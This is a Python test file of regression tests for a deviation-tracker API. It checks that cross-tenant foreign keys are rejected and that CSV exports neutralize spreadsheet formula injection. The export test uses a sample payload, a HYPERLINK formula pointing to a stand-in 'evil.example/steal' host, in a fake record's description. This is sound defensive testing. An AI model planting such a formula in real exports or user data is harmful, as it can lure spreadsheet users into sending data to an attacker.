"""Security hardening: a client-supplied foreign key (study/room/category/
GLP-subsection/user) must not be settable to another company's row. Direct
regression tests for the fix in ``services/deviations.py::_validate_company_scoped_refs``
and ``services/capa.py::_validate_owner`` — before this fix, a bare ``setattr``
accepted any id that merely existed *somewhere* in the table, not just within
the caller's own tenant (e.g. a cross-tenant ``reported_by_id`` would make the
escalation sweep notify a stranger in another company about this one's data).

Also covers the CSV/XLSX export formula-injection fix (OWASP CWE-1236) in
``services/exports.py``.
"""

from __future__ import annotations

import uuid

import pytest

from api.v1.deviation_tracker.models import DeviationCategory
from api.v1.deviation_tracker.services.exports import export_deviations

from .conftest import auth_only


@pytest.fixture
def other_company(db):
    from api.v1.company.models import Company

    company = Company(
        id=uuid.uuid4(), company_name=f"Other Tenant {uuid.uuid4().hex[:8]}"
    )
    db.add(company)
    db.commit()
    db.refresh(company)
    return company


@pytest.fixture
def other_company_user(db, other_company):
    from api.v1.users.models import User

    user = User(
        id=uuid.uuid4(),
        email=f"other_{uuid.uuid4().hex[:8]}@test.com",
        password="not-a-real-hash",
        company_id=other_company.id,
        active=True,
        email_verified=True,
    )
    db.add(user)
    db.commit()
    db.refresh(user)
    return user


@pytest.fixture
def other_company_category(db, other_company):
    category = DeviationCategory(
        id=uuid.uuid4(),
        company_id=other_company.id,
        code="OTHER",
        name="Other Co Category",
    )
    db.add(category)
    db.commit()
    db.refresh(category)
    return category


def test_cannot_create_deviation_referencing_another_companys_category(
    client, seeded_config, dvt_reporter_headers, other_company_category
):
    resp = client.post(
        "/deviation_tracker/deviations",
        headers=auth_only(dvt_reporter_headers),
        json={
            "record_type": "deviation",
            "description": "x",
            "date_of_occurrence": "2026-01-01",
            "category_id": str(other_company_category.id),
        },
    )
    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "reference.not_found"


def test_cannot_set_reported_by_to_another_companys_user(
    client, seeded_config, dvt_reporter_headers, other_company_user
):
    resp = client.post(
        "/deviation_tracker/deviations",
        headers=auth_only(dvt_reporter_headers),
        json={
            "record_type": "deviation",
            "description": "x",
            "date_of_occurrence": "2026-01-01",
            "reported_by_id": str(other_company_user.id),
        },
    )
    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "reference.not_found"

    # Also blocked on PATCH, not just create.
    create_resp = client.post(
        "/deviation_tracker/deviations",
        headers=auth_only(dvt_reporter_headers),
        json={
            "record_type": "deviation",
            "description": "x",
            "date_of_occurrence": "2026-01-01",
        },
    )
    assert create_resp.status_code == 200, create_resp.text
    deviation_id = create_resp.json()["id"]

    patch_resp = client.patch(
        f"/deviation_tracker/deviations/{deviation_id}",
        headers=auth_only(dvt_reporter_headers),
        json={"reported_by_id": str(other_company_user.id)},
    )
    assert patch_resp.status_code == 422, patch_resp.text
    assert patch_resp.json()["code"] == "reference.not_found"


def test_cannot_set_responsible_to_another_companys_user(
    client,
    seeded_config,
    dvt_reporter_headers,
    dvt_investigator_headers,
    other_company_user,
):
    create_resp = client.post(
        "/deviation_tracker/deviations",
        headers=auth_only(dvt_reporter_headers),
        json={
            "record_type": "deviation",
            "description": "x",
            "date_of_occurrence": "2026-01-01",
        },
    )
    assert create_resp.status_code == 200, create_resp.text
    deviation_id = create_resp.json()["id"]

    resp = client.put(
        f"/deviation_tracker/deviations/{deviation_id}/responsible",
        headers=auth_only(dvt_investigator_headers),
        json={"user_ids": [str(other_company_user.id)]},
    )
    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "reference.not_found"


def test_cannot_set_capa_owner_to_another_companys_user(
    client,
    seeded_config,
    dvt_reporter_headers,
    dvt_qa_reviewer_headers,
    other_company_user,
):
    create_resp = client.post(
        "/deviation_tracker/deviations",
        headers=auth_only(dvt_reporter_headers),
        json={
            "record_type": "deviation",
            "description": "x",
            "date_of_occurrence": "2026-01-01",
        },
    )
    deviation_id = create_resp.json()["id"]
    capa_resp = client.post(
        f"/deviation_tracker/deviations/{deviation_id}/convert-to-capa",
        headers=auth_only(dvt_qa_reviewer_headers),
    )
    assert capa_resp.status_code == 200, capa_resp.text
    capa_id = capa_resp.json()["id"]

    resp = client.patch(
        f"/deviation_tracker/capas/{capa_id}",
        headers=auth_only(dvt_qa_reviewer_headers),
        json={"owner_id": str(other_company_user.id)},
    )
    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "reference.not_found"


def test_csv_export_neutralizes_formula_injection():
    """A deviation `description` of `=HYPERLINK(...)` must not reach the CSV
    as a live formula — Excel/Sheets/LibreOffice all treat a leading `'` as
    "force text", the standard OWASP CWE-1236 mitigation."""

    class _FakeDeviation:
        deviation_number = "DEV-2026-0001"

        class record_type:
            value = "deviation"

        class severity:
            value = "none"

        functional_area = None
        department_impacted = None

        class state:
            value = "draft"

        date_of_occurrence = None
        date_initiated = None
        study_day = None
        due_date = None
        capa_required = False
        description = '=HYPERLINK("http://evil.example/steal","click")'
        affected_animal = None
        is_active = True

    payload = export_deviations([_FakeDeviation()], fmt="csv").decode("utf-8")
    assert "'=HYPERLINK" in payload
    # The raw, un-neutralized formula must never appear in the output.
    assert '\n=HYPERLINK("http://evil.example' not in payload.replace("\r", "")
